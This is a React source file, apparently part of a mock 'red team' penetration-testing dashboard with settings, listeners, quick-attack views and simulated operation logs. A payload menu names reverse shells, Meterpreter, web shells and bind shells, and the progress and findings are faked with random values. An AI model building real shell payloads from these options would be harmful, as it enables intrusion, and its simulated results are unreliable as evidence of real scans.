    <div className="space-y-6">
      {/* Global Settings */}
      <Card className="bg-gray-900/50 border-gray-800">
        <CardHeader className="pb-3">
          <CardTitle className="text-base text-white flex items-center gap-2">
            <Settings className="w-4 h-4 text-red-400" />
            Global Settings
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-6">
          {/* Operation Mode */}
          <div>
            <label className="text-xs text-gray-400 mb-2 block">Operation Mode</label>
            <div className="grid grid-cols-3 gap-3">
              {(['stealth', 'aggressive', 'automated'] as const).map((mode) => (
                <button
                  key={mode}
                  onClick={() => onUpdateSetting('operationMode', mode)}
                  className={`
                    p-3 rounded-lg border transition-all text-center
                    ${settings.operationMode === mode
                      ? 'border-red-500 bg-red-500/10 text-red-400'
                      : 'border-gray-700 bg-gray-800/50 text-gray-400 hover:border-gray-600'
                    }
                  `}
                >
                  <div className="text-lg mb-1">
                    {mode === 'stealth' ? '🥷' : mode === 'aggressive' ? '⚔️' : '🤖'}
                  </div>
                  <span className="text-xs font-medium capitalize">{mode}</span>
                </button>
              ))}
            </div>
          </div>

          {/* Default Payload & Encoding */}
          <div className="grid grid-cols-2 gap-4">
            <div>
              <label className="text-xs text-gray-400 mb-1.5 block">Default Payload</label>
              <Select
                value={settings.defaultPayload}
                onValueChange={(val) => onUpdateSetting('defaultPayload', val)}
              >
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="reverse_shell_tcp">Reverse Shell (TCP)</SelectItem>
                  <SelectItem value="reverse_shell_http">Reverse Shell (HTTP)</SelectItem>
                  <SelectItem value="meterpreter">Meterpreter</SelectItem>
                  <SelectItem value="web_shell">Web Shell</SelectItem>
                  <SelectItem value="bind_shell">Bind Shell</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1.5 block">Default Encoding</label>
              <Select
                value={settings.encoding}
                onValueChange={(val) => onUpdateSetting('encoding', val)}
              >
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="none">None</SelectItem>
                  <SelectItem value="base64">Base64</SelectItem>
                  <SelectItem value="hex">Hex</SelectItem>
                  <SelectItem value="url">URL</SelectItem>
                  <SelectItem value="xor">XOR</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>

          {/* Timeout & Retries */}
          <div className="grid grid-cols-2 gap-4">
            <div>
              <label className="text-xs text-gray-400 mb-1.5 flex justify-between">
                <span>Timeout (seconds)</span>
                <span className="text-white">{settings.timeout}s</span>
              </label>
              <Slider
                value={[settings.timeout]}
                onValueChange={(val) => onUpdateSetting('timeout', val[0])}
                min={30}
                max={3600}
                step={30}
              />
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1.5 flex justify-between">
                <span>Max Retries</span>
                <span className="text-white">{settings.maxRetries}</span>
              </label>
              <Slider
                value={[settings.maxRetries]}
                onValueChange={(val) => onUpdateSetting('maxRetries', val[0])}
                min={0}
                max={10}
                step={1}
              />
            </div>
          </div>

          {/* Toggles */}
          <div className="grid grid-cols-2 gap-4">
            {[
              { key: 'verboseLogging' as const, label: 'Verbose Logging', icon: Terminal },
              { key: 'autoSave' as const, label: 'Auto-save Sessions', icon: Save },
              { key: 'notifications' as const, label: 'Notifications', icon: Bell },
              { key: 'soundEffects' as const, label: 'Sound Effects', icon: Volume2 },
            ].map(({ key, label, icon: Icon }) => (
              <div key={key} className="flex items-center justify-between p-3 rounded-lg bg-gray-800/50">
                <div className="flex items-center gap-2">
                  <Icon className="w-4 h-4 text-gray-400" />
                  <span className="text-sm text-gray-300">{label}</span>
                </div>
                <Switch
                  checked={settings[key]}
                  onCheckedChange={(val) => onUpdateSetting(key, val)}
                />
              </div>
            ))}
          </div>

          {/* Terminal Settings */}
          <div className="grid grid-cols-2 gap-4">
            <div>
              <label className="text-xs text-gray-400 mb-1.5 block">Terminal Font</label>
              <Select
                value={settings.terminalFont}
                onValueChange={(val) => onUpdateSetting('terminalFont', val)}
              >
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="JetBrains Mono">JetBrains Mono</SelectItem>
                  <SelectItem value="Fira Code">Fira Code</SelectItem>
                  <SelectItem value="Source Code Pro">Source Code Pro</SelectItem>
                  <SelectItem value="Monaco">Monaco</SelectItem>
                  <SelectItem value="Courier New">Courier New</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1.5 flex justify-between">
                <span>Font Size</span>
                <span className="text-white">{settings.terminalFontSize}px</span>
              </label>
              <Slider
                value={[settings.terminalFontSize]}
                onValueChange={(val) => onUpdateSetting('terminalFontSize', val[0])}
                min={10}
                max={24}
                step={1}
              />
            </div>
          </div>
        </CardContent>
      </Card>

      {/* Listener Configurations */}
      <Card className="bg-gray-900/50 border-gray-800">
        <CardHeader className="pb-3">
          <div className="flex items-center justify-between">
            <CardTitle className="text-base text-white flex items-center gap-2">
              <Radio className="w-4 h-4 text-red-400" />
              Listener Configurations
            </CardTitle>
            <Button size="sm" className="h-7 text-xs bg-red-600 hover:bg-red-700 gap-1">
              <Plus className="w-3 h-3" />
              Add Listener
            </Button>
          </div>
        </CardHeader>
        <CardContent>
          <div className="space-y-3">
            {listeners.map((listener) => (
              <div
                key={listener.id}
                className="flex items-center justify-between p-4 rounded-lg bg-gray-800/50 border border-gray-700/50"
              >
                <div className="flex items-center gap-4">
                  <div className={`w-3 h-3 rounded-full ${listener.active ? 'bg-green-500 animate-pulse' : 'bg-gray-600'}`} />
                  <div>
                    <h4 className="font-medium text-white text-sm">{listener.name}</h4>
                    <div className="flex items-center gap-2 mt-0.5">
                      <code className="text-xs text-gray-400 bg-gray-900 px-1.5 py-0.5 rounded">
                        {listener.host}:{listener.port}
                      </code>
                      <Badge variant="secondary" className="text-[10px] bg-gray-800 text-gray-400">
                        {listener.protocol.toUpperCase()}
                      </Badge>
                      <Badge variant="secondary" className="text-[10px] bg-gray-800 text-gray-400">
                        {listener.type}
                      </Badge>
                    </div>
                  </div>
                </div>

                <div className="flex items-center gap-2">
                  <Switch
                    checked={listener.active}
                    onCheckedChange={() => onToggleListener(listener.id)}
                  />
                  <Button variant="ghost" size="sm" className="h-7 w-7 p-0 text-gray-400 hover:text-white">
                    <Settings className="w-3.5 h-3.5" />
                  </Button>
                  <Button variant="ghost" size="sm" className="h-7 w-7 p-0 text-gray-400 hover:text-red-400">
                    <Trash2 className="w-3.5 h-3.5" />
                  </Button>
                </div>
              </div>
            ))}

            {listeners.length === 0 && (
              <div className="text-center py-6 text-gray-500">
                <Radio className="w-6 h-6 mx-auto mb-2 opacity-50" />
                <p>No listeners configured</p>
              </div>
            )}
          </div>
        </CardContent>
      </Card>
    </div>
  );
}

// ============================================================================
// MAIN COMPONENT
// ============================================================================

export function AdvancedToolsDashboard() {
  // State Management
  const [selectedTool, setSelectedTool] = useState<ToolConfig | null>(null);
  const [selectedCategory, setSelectedCategory] = useState<ToolCategory | 'all'>('all');
  const [searchQuery, setSearchQuery] = useState('');
  const [activeView, setActiveView] = useState<'tools' | 'quick' | 'ops' | 'sessions' | 'config'>('tools');
  const [operations, setOperations] = useState<Operation[]>(SAMPLE_OPERATIONS);
  const [sessions, setSessions] = useState<Session[]>([]);
  const [listeners, setListeners] = useState<ListenerConfig[]>(DEFAULT_LISTENERS);
  const [settings, setSettings] = useState<GlobalSettings>(DEFAULT_SETTINGS);
  const [systemTime, setSystemTime] = useState(new Date());
  const [isFullscreen, setIsFullscreen] = useState(false);

  // Update system time every second
  useEffect(() => {
    const timer = setInterval(() => setSystemTime(new Date()), 1000);
    return () => clearInterval(timer);
  }, []);

  // Simulate running operation updates
  useEffect(() => {
    const runningOps = operations.filter((op) => op.status === 'running');
    if (runningOps.length > 0) {
      const interval = setInterval(() => {
        setOperations((prev) =>
          prev.map((op) => {
            if (op.status !== 'running') return op;
            const newProgress = Math.min(op.progress + Math.random() * 5, 95);
            
            // Simulate completion at 100%
            if (newProgress >= 95 && Math.random() > 0.7) {
              return {
                ...op,
                status: 'completed' as const,
                progress: 100,
                endTime: new Date().toISOString(),
                results: [
                  ...(op.results || []),
                  {
                    timestamp: new Date().toLocaleTimeString(),
                    type: 'success' as const,
                    message: 'Operation completed successfully!',
                  },
                ],
              };
            }

            // Occasionally add new log entries
            const newResults = [...(op.results || [])];
            if (Math.random() > 0.6) {
              const messages = [
                'Scanning target ports...',
                'Analyzing response headers...',
                'Testing vulnerability vectors...',
                'Enumerating services...',
                'Checking exploit applicability...',
                'Generating attack payload...',
                'Sending probe packets...',
                'Monitoring for responses...',
                'Parsing received data...',
                'Updating attack state...',
              ];
              newResults.push({
                timestamp: new Date().toLocaleTimeString(),
                type: ['info', 'info', 'info', 'warning', 'success'][Math.floor(Math.random() * 5)] as OperationResult['type'],
                message: messages[Math.floor(Math.random() * messages.length)],
              });
            }

            return { ...op, progress: newProgress, results: newResults.slice(-50) };
          })
        );
      }, 2000);

      return () => clearInterval(interval);
    }
  }, [operations]);

  // Handlers
  const handleStartOperation = useCallback((toolId: string, target: string) => {
    const tool = TOOLS_DATA.find((t) => t.id === toolId);
    if (!tool) return;

    const newOperation: Operation = {
      id: generateId(),
      toolId,
      toolName: tool.name,
      target,
      status: 'running',
      startTime: new Date().toISOString(),
      progress: 0,
      results: [
        {
          timestamp: new Date().toLocaleTimeString(),
          type: 'info',
          message: `Initializing ${tool.name} v${tool.version}...`,
        },
        {
          timestamp: new Date().toLocaleTimeString(),
          type: 'info',
          message: `Connecting to target: ${target}`,
        },
        {
          timestamp: new Date().toLocaleTimeString(),
          type: 'success',
          message: `Connection established. Starting reconnaissance...`,
        },
      ],
    };

    setOperations((prev) => [newOperation, ...prev]);
  }, []);

  const handleStopOperation = useCallback((operationId: string) => {
    setOperations((prev) =>
      prev.map((op) =>
        op.id === operationId
          ? {
              ...op,
              status: 'failed' as const,
              endTime: new Date().toISOString(),
              results: [
                ...(op.results || []),
                {
                  timestamp: new Date().toLocaleTimeString(),
                  type: 'warning' as const,
                  message: 'Operation stopped by user',
                },
              ],
            }
          : op
      )
    );
  }, []);

  const handleSaveSession = useCallback((session: Partial<Session>) => {
    if (!session.id || !session.name) return;
    setSessions((prev) => [{ ...session } as Session, ...prev]);
  }, []);

  const handleDeleteSession = useCallback((sessionId: string) => {
    setSessions((prev) => prev.filter((s) => s.id !== sessionId));
  }, []);

  const handleToggleListener = useCallback((listenerId: string) => {
    setListeners((prev) =>
      prev.map((l) =>
        l.id === listenerId ? { ...l, active: !l.active } : l
      )
    );
  }, []);

  const handleUpdateSetting = useCallback(<K extends keyof GlobalSettings>(
    key: K,
    value: GlobalSettings[K]
  ) => {
    setSettings((prev) => ({ ...prev, [key]: value }));
  }, []);

  // Filtered tools
  const filteredTools = TOOLS_DATA.filter((tool) => {
    const matchesSearch = tool.name.toLowerCase().includes(searchQuery.toLowerCase()) ||
      tool.description.toLowerCase().includes(searchQuery.toLowerCase()) ||
      tool.features.some((f) => f.toLowerCase().includes(searchQuery.toLowerCase()));
    const matchesCategory = selectedCategory === 'all' || tool.category === selectedCategory;
    return matchesSearch && matchesCategory;
  });

  // Group tools by category
  const toolsByCategory = filteredTools.reduce((acc, tool) => {
    if (!acc[tool.category]) acc[tool.category] = [];
    acc[tool.category].push(tool);
    return acc;
  }, {} as Record<ToolCategory, ToolConfig[]>);

  // Category definitions
  const categories: { id: ToolCategory | 'all'; name: string; icon: React.ElementType; color: string }[] = [
    { id: 'all', name: 'All Tools', icon: Grid3X3, color: 'bg-gray-600' },
    { id: 'exploitation', name: 'Exploitation', icon: Bug, color: 'bg-red-600' },
    { id: 'privesc', name: 'Privilege Escalation', icon: ShieldOff, color: 'bg-orange-600' },
    { id: 'lateral', name: 'Lateral Movement', icon: UserX, color: 'bg-purple-600' },
    { id: 'credential', name: 'Credentials', icon: Key, color: 'bg-yellow-600' },
    { id: 'network', name: 'Network', icon: Network, color: 'bg-blue-600' },
    { id: 'crypto', name: 'Crypto', icon: LockKeyholeOpen, color: 'bg-cyan-600' },
    { id: 'wireless', name: 'Wireless', icon: Wifi, color: 'bg-emerald-600' },
  ];

  // Online tools count
  const onlineCount = TOOLS_DATA.filter((t) => t.status === 'online').length;
  const totalCount = TOOLS_DATA.length;

  return (
    <TooltipProvider>
      <div className="min-h-screen bg-gradient-to-br from-[#0a0e17] via-[#111827] to-[#0a0e17] text-white">
        {/* Header */}
        <header className="sticky top-0 z-40 bg-[#0a0e17]/95 backdrop-blur-md border-b border-gray-800">
          <div className="max-w-[1800px] mx-auto px-4 py-4">
            <div className="flex items-center justify-between">
              {/* Left - Title & Branding */}
              <div className="flex items-center gap-4">
                <div className="relative">
                  <div className="absolute inset-0 bg-red-500 blur-xl opacity-20 rounded-full" />
                  <div className="relative p-3 rounded-xl bg-gradient-to-br from-red-600 to-red-800 shadow-lg shadow-red-500/30">
                    <Skull className="w-7 h-7 text-white" />
                  </div>
                </div>
                <div>
                  <h1 className="text-xl md:text-2xl font-bold tracking-tight bg-gradient-to-r from-red-400 via-orange-400 to-red-400 bg-clip-text text-transparent">
                    ADVANCED PENETRATION TESTING TOOLKIT
                  </h1>
                  <p className="text-xs text-gray-500 hidden sm:block">
                    Professional Red Team Operations Center
                  </p>
                </div>
              </div>

              {/* Center - System Status (Desktop) */}
              <div className="hidden lg:flex items-center gap-6">
                {/* Operation Mode Badge */}
                <div className="flex items-center gap-2 px-3 py-1.5 rounded-full bg-gray-800/50 border border-gray-700">
                  <div className={`w-2 h-2 rounded-full ${
                    settings.operationMode === 'stealth' ? 'bg-blue-500' :
                    settings.operationMode === 'aggressive' ? 'bg-red-500' :
                    'bg-purple-500 animate-pulse'
                  }`} />
                  <span className="text-xs font-medium capitalize text-gray-300">
                    {settings.operationMode} Mode
                  </span>
                </div>

                {/* Tools Status */}
                <div className="flex items-center gap-2 text-xs text-gray-400">
                  <Activity className="w-4 h-4 text-green-400" />
                  <span>{onlineCount}/{totalCount} Tools Online</span>
                </div>

                {/* Running Operations */}
                <div className="flex items-center gap-2 text-xs text-gray-400">
                  <Zap className="w-4 h-4 text-amber-400" />
              <span>{operations.filter(o => o.status === 'running').length} Active Ops</span>
                </div>

                {/* System Time */}
                <div className="flex items-center gap-2 text-xs text-gray-400 font-mono">
                  <Clock className="w-4 h-4" />
                  <span>{systemTime.toLocaleTimeString()}</span>
                </div>
              </div>

              {/* Right - Actions */}
              <div className="flex items-center gap-2">
                <Tooltip>
                  <TooltipTrigger asChild>
                    <Button
                      variant="ghost"
                      size="sm"
                      className="text-gray-400 hover:text-white hover:bg-gray-800"
                      onClick={() => setIsFullscreen(!isFullscreen)}
                    >
                      {isFullscreen ? <Minimize2 className="w-4 h-4" /> : <Maximize2 className="w-4 h-4" />}
                    </Button>
                  </TooltipTrigger>
                  <TooltipContent>
                    <p>{isFullscreen ? 'Exit Fullscreen' : 'Fullscreen'}</p>
                  </TooltipContent>
                </Tooltip>

                <Tooltip>
                  <TooltipTrigger asChild>
                    <Button
                      variant="ghost"
                      size="sm"
                      className="text-gray-400 hover:text-white hover:bg-gray-800"
                    >
                      <RefreshCw className="w-4 h-4" />
                    </Button>
                  </TooltipTrigger>
                  <TooltipContent>
                    <p>Refresh All Tools</p>
                  </TooltipContent>
                </Tooltip>

                <DropdownMenu>
                  <DropdownMenuTrigger asChild>
                    <Button
                      variant="ghost"
                      size="sm"
                      className="text-gray-400 hover:text-white hover:bg-gray-800"
                    >
                      <Settings className="w-4 h-4" />
                    </Button>
                  </DropdownMenuTrigger>
                  <DropdownMenuContent align="end" className="bg-gray-900 border-gray-700 w-56">
                    <DropdownMenuItem className="text-gray-300 focus:text-white focus:bg-gray-800">
                      <UserX className="w-4 h-4 mr-2" />
                      Profile Settings
                    </DropdownMenuItem>
                    <DropdownMenuItem className="text-gray-300 focus:text-white focus:bg-gray-800">
                      <Shield className="w-4 h-4 mr-2" />
                      Security Options
                    </DropdownMenuItem>
                    <DropdownMenuItem className="text-gray-300 focus:text-white focus:bg-gray-800">
                      <Database className="w-4 h-4 mr-2" />
                      Data Management
                    </DropdownMenuItem>
                    <DropdownMenuSeparator className="bg-gray-700" />
                    <DropdownMenuItem className="text-gray-300 focus:text-white focus:bg-gray-800">
                      <HelpCircle className="w-4 h-4 mr-2" />
                      Documentation
                    </DropdownMenuItem>
                    <DropdownMenuItem className="text-red-400 focus:text-red-300 focus:bg-red-500/10">
                      <Power className="w-4 h-4 mr-2" />
                      Shutdown
                    </DropdownMenuItem>
                  </DropdownMenuContent>
                </DropdownMenu>
              </div>
            </div>

            {/* Mobile Status Bar */}
            <div className="lg:hidden flex items-center gap-4 mt-3 pt-3 border-t border-gray-800">
              <div className="flex items-center gap-2 px-2 py-1 rounded-full bg-gray-800/50">
                <div className={`w-2 h-2 rounded-full ${
                  settings.operationMode === 'stealth' ? 'bg-blue-500' :
                  settings.operationMode === 'aggressive' ? 'bg-red-500' :
                  'bg-purple-500 animate-pulse'
                }`} />
                <span className="text-[10px] font-medium capitalize text-gray-400">
                  {settings.operationMode}
                </span>
              </div>
              <div className="flex items-center gap-1.5 text-[10px] text-gray-500">
                <Activity className="w-3 h-3 text-green-400" />
                {onlineCount}/{totalCount}
              </div>
              <div className="flex items-center gap-1.5 text-[10px] text-gray-500">
                <Zap className="w-3 h-3 text-amber-400" />
                {operations.filter(o => o.status === 'running').length} ops
              </div>
              <div className="ml-auto text-[10px] text-gray-500 font-mono">
                {systemTime.toLocaleTimeString()}
              </div>
            </div>
          </div>
        </header>

        {/* Main Navigation Tabs */}
        <nav className="sticky top-[73px] lg:top-[89px] z-30 bg-[#111827]/95 backdrop-blur-md border-b border-gray-800">
          <div className="max-w-[1800px] mx-auto px-4">
            <div className="flex items-center gap-1 overflow-x-auto scrollbar-hide py-2">
              {[
                { id: 'tools' as const, icon: Grid3X3, label: 'Tool Categories' },
                { id: 'quick' as const, icon: Zap, label: 'Quick Attacks' },
                { id: 'ops' as const, icon: Activity, label: 'Operations' },
                { id: 'sessions' as const, icon: FolderOpen, label: 'Sessions' },
                { id: 'config' as const, icon: Settings, label: 'Configuration' },
              ].map(({ id, icon: Icon, label }) => (
                <button
                  key={id}
                  onClick={() => setActiveView(id)}
                  className={`
                    flex items-center gap-2 px-4 py-2 rounded-lg text-sm font-medium whitespace-nowrap transition-all
                    ${activeView === id
                      ? 'bg-red-600 text-white shadow-lg shadow-red-500/25'
                      : 'text-gray-400 hover:text-white hover:bg-gray-800'
                    }
                  `}
                >
                  <Icon className="w-4 h-4" />
                  {label}
                  {id === 'ops' && operations.filter(o => o.status === 'running').length > 0 && (
                    <span className="w-5 h-5 flex items-center justify-center rounded-full bg-amber-500 text-[10px] text-black font-bold">
                      {operations.filter(o => o.status === 'running').length}
                    </span>
                  )}
                </button>
              ))}
            </div>
          </div>
        </nav>

        {/* Main Content */}
        <main className="max-w-[1800px] mx-auto px-4 py-6">
          {/* Tools View */}
          {activeView === 'tools' && (
            <div className="space-y-6">
              {/* Search & Filters Bar */}
              <div className="flex flex-col sm:flex-row gap-4">
                {/* Search Input */}
                <div className="relative flex-1">
                  <Search className="absolute left-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-500" />
                  <Input
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    placeholder="Search tools, features, CVEs..."
                    className="pl-10 bg-gray-900/50 border-gray-700 text-white placeholder:text-gray-600 focus:border-red-500"
                  />
                </div>

                {/* Category Filters */}
                <div className="flex gap-2 overflow-x-auto pb-1">
                  {categories.map(({ id, name, icon: CatIcon, color }) => (
                    <button
                      key={id}
                      onClick={() => setSelectedCategory(id)}
                      className={`
                        flex items-center gap-1.5 px-3 py-2 rounded-lg text-xs font-medium whitespace-nowrap transition-all
                        ${selectedCategory === id
                          ? 'bg-red-600 text-white shadow-md'
                          : 'bg-gray-800/50 text-gray-400 hover:text-white hover:bg-gray-700'
                        }
                      `}
                    >
                      <CatIcon className="w-3.5 h-3.5" />
                      {name}
                      {id !== 'all' && (
                        <span className="opacity-60">
                          ({TOOLS_DATA.filter(t => t.category === id).length})
                        </span>
                      )}
                    </button>
                  ))}
                </div>
              </div>

              {/* Results Count */}
              <div className="flex items-center justify-between">
                <p className="text-sm text-gray-500">
                  Showing <span className="text-white font-medium">{filteredTools.length}</span> of{' '}
                  <span className="text-white font-medium">{totalCount}</span> tools
                  {searchQuery && (
                    <span className="ml-2">
                      for "<span className="text-red-400">{searchQuery}</span>"
                    </span>
                  )}
                </p>
                
                <div className="flex items-center gap-2">
                  <Button
                    variant="ghost"
                    size="sm"
                    className="text-gray-400 hover:text-white h-8"
                    onClick={() => {
                      setSearchQuery('');
                      setSelectedCategory('all');
                    }}
                  >
                    <Filter className="w-3.5 h-3.5 mr-1" />
                    Clear Filters
                  </Button>
                </div>
              </div>

              {/* Tool Categories */}
              {(selectedCategory === 'all' ? Object.entries(toolsByCategory) : [[selectedCategory, filteredTools]] as [string, ToolConfig[]][]).map(
                ([category, tools]: [string, ToolConfig[]]) => {
                  const catDef = categories.find((c) => c.id === category);
                  if (!catDef || tools.length === 0) return null;
                  
                  const CategoryIcon = catDef.icon;
                  
                  return (
                    <CategorySection
                      key={category}
                      title={catDef.name}
                      icon={CategoryIcon}
                      color={catDef.color}
                      tools={tools}
                      selectedToolId={selectedTool?.id || null}
                      onSelectTool={setSelectedTool}
                    />
                  );
                }
              )}

              {/* No Results */}
              {filteredTools.length === 0 && (
                <div className="text-center py-16">
                  <Search className="w-16 h-16 mx-auto mb-4 text-gray-700" />
                  <h3 className="text-xl font-semibold text-gray-400 mb-2">No tools found</h3>
                  <p className="text-gray-500 mb-4">
                    Try adjusting your search or filter criteria
                  </p>
                  <Button
                    variant="outline"
                    className="border-gray-700 text-gray-400 hover:text-white"
                    onClick={() => {
                      setSearchQuery('');
                      setSelectedCategory('all');
                    }}
                  >
                    Reset All Filters
                  </Button>
                </div>
              )}
            </div>
          )}

          {/* Quick Attacks View */}
          {activeView === 'quick' && (
            <div className="space-y-6">
              <div className="flex items-center gap-3 mb-6">
                <div className="p-2.5 rounded-lg bg-gradient-to-br from-red-500/20 to-orange-500/20">
                  <Zap className="w-6 h-6 text-red-400" />
                </div>
                <div>
                  <h2 className="text-xl font-bold text-white">Quick Attack Sequences</h2>
                  <p className="text-sm text-gray-400">
                    Pre-configured attack chains for common penetration testing scenarios
                  </p>
                </div>
              </div>

              <QuickAttacksPanel
                attacks={QUICK_ATTACKS}
                onLaunch={(attackId) => {
                  const attack = QUICK_ATTACKS.find((a) => a.id === attackId);
                  if (attack) {
                    // Launch first tool in chain
                    const firstToolId = attack.tools[0];
                    const tool = TOOLS_DATA.find((t) => t.id === firstToolId);
                    if (tool) {
                      setSelectedTool(tool);
                    }
                  }
                }}
              />

              {/* Danger Warning */}
              <Card className="bg-gradient-to-r from-red-900/20 to-orange-900/20 border-red-500/30">
                <CardContent className="p-4 flex items-start gap-3">
                  <AlertTriangle className="w-5 h-5 text-red-400 shrink-0 mt-0.5" />
                  <div>
                    <h4 className="font-semibold text-red-400 text-sm">Warning: Professional Use Only</h4>
                    <p className="text-xs text-gray-400 mt-1">
                      These attack sequences are designed for authorized penetration testing only.
                      Ensure you have explicit written permission before targeting any systems.
                      Unauthorized access to computer systems is illegal under the Computer Fraud and Abuse Act (CFAA)
                      and similar laws worldwide.
                    </p>
                  </div>
                </CardContent>
              </Card>
            </div>
          )}

          {/* Operations Dashboard View */}
          {activeView === 'ops' && (
            <div className="space-y-6">
              <div className="flex items-center gap-3 mb-6">
                <div className="p-2.5 rounded-lg bg-gradient-to-br from-blue-500/20 to-cyan-500/20">
                  <Activity className="w-6 h-6 text-blue-400" />
                </div>
                <div>
                  <h2 className="text-xl font-bold text-white">Operations Dashboard</h2>
                  <p className="text-sm text-gray-400">
                    Monitor and manage all active and historical operations
                  </p>
                </div>
              </div>

              <OperationsDashboard
                operations={operations}
                onStopOperation={handleStopOperation}
              />

              {/* Recent Findings Summary */}
              <Card className="bg-gray-900/50 border-gray-800">
                <CardHeader className="pb-3">
                  <CardTitle className="text-base text-white flex items-center gap-2">
                    <FileWarning className="w-4 h-4 text-red-400" />
                    Recent Findings Summary
                  </CardTitle>
                </CardHeader>
                <CardContent>
                  <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
                    {[
                      { severity: 'critical' as const, count: 1, color: 'text-red-400 bg-red-400/10' },
                      { severity: 'high' as const, count: 1, color: 'text-orange-400 bg-orange-400/10' },
                      { severity: 'medium' as const, count: 1, color: 'text-yellow-400 bg-yellow-400/10' },
                      { severity: 'low' as const, count: 1, color: 'text-blue-400 bg-blue-400/10' },
                    ].map(({ severity, count, color }) => (
                      <div key={severity} className={`p-3 rounded-lg ${color}`}>
                        <div className="flex items-center justify-between">
                          <span className="text-2xl font-bold">{count}</span>
                          <Badge className={`${color} border-current`}>
                            {severity.toUpperCase()}
                          </Badge>
                        </div>
                        <p className="text-xs opacity-70 mt-1 capitalize">{severity} findings</p>
                      </div>
                    ))}
                  </div>
                </CardContent>
              </Card>
            </div>
          )}

          {/* Sessions View */}
          {activeView === 'sessions' && (
            <div className="space-y-6">
              <div className="flex items-center gap-3 mb-6">
                <div className="p-2.5 rounded-lg bg-gradient-to-br from-purple-500/20 to-pink-500/20">
                  <FolderOpen className="w-6 h-6 text-purple-400" />
                </div>
                <div>
                  <h2 className="text-xl font-bold text-white">Session Management</h2>
                  <p className="text-sm text-gray-400">
                    Save, load, and export your penetration testing sessions
                  </p>
                </div>
              </div>

              <SessionManager
                sessions={sessions}
                onSaveSession={handleSaveSession}
                onLoadSession={(sessionId) => {
                  console.log('Loading session:', sessionId);
                }}
                onDeleteSession={handleDeleteSession}
              />
            </div>
          )}

          {/* Configuration View */}
          {activeView === 'config' && (
            <div className="space-y-6">
              <div className="flex items-center gap-3 mb-6">
                <div className="p-2.5 rounded-lg bg-gradient-to-br from-gray-500/20 to-slate-500/20">
                  <Settings className="w-6 h-6 text-gray-400" />
                </div>
                <div>
                  <h2 className="text-xl font-bold text-white">Tool Configurations</h2>
                  <p className="text-sm text-gray-400">
                    Configure global settings, listeners, and defaults
                  </p>
                </div>
              </div>

              <ToolConfigs
                listeners={listeners}
                settings={settings}
                onUpdateSetting={handleUpdateSetting}
                onToggleListener={handleToggleListener}
              />
            </div>
          )}
        </main>

        {/* Footer */}
        <footer className="mt-auto border-t border-gray-800 bg-[#0a0e17]/50">
          <div className="max-w-[1800px] mx-auto px-4 py-4">
            <div className="flex flex-col sm:flex-row items-center justify-between gap-4">
              <div className="flex items-center gap-4 text-xs text-gray-500">
                <span className="flex items-center gap-1.5">
                  <Shield className="w-3.5 h-3.5 text-red-500" />
                  Advanced PT Toolkit v3.0
                </span>
                <span>|</span>
                <span>AUTHORIZED USE ONLY</span>
              </div>

              <div className="flex items-center gap-4">
                <div className="flex items-center gap-2">
                  <div className="w-2 h-2 rounded-full bg-green-500 animate-pulse" />
                  <span className="text-xs text-gray-500">System Operational</span>
                </div>
                <div className="text-xs text-gray-600">
                  Build: {new Date().toISOString().split('T')[0]}-{Math.floor(Math.random() * 9999)}
                </div>
              </div>
            </div>
          </div>
        </footer>

        {/* Tool Panel Modal */}
        {selectedTool && (
          <ToolPanel
            tool={selectedTool}
            onClose={() => setSelectedTool(null)}
            operations={operations}
            onStartOperation={handleStartOperation}
          />
        )}
      </div>
    </TooltipProvider>
  );
}

export default AdvancedToolsDashboard;
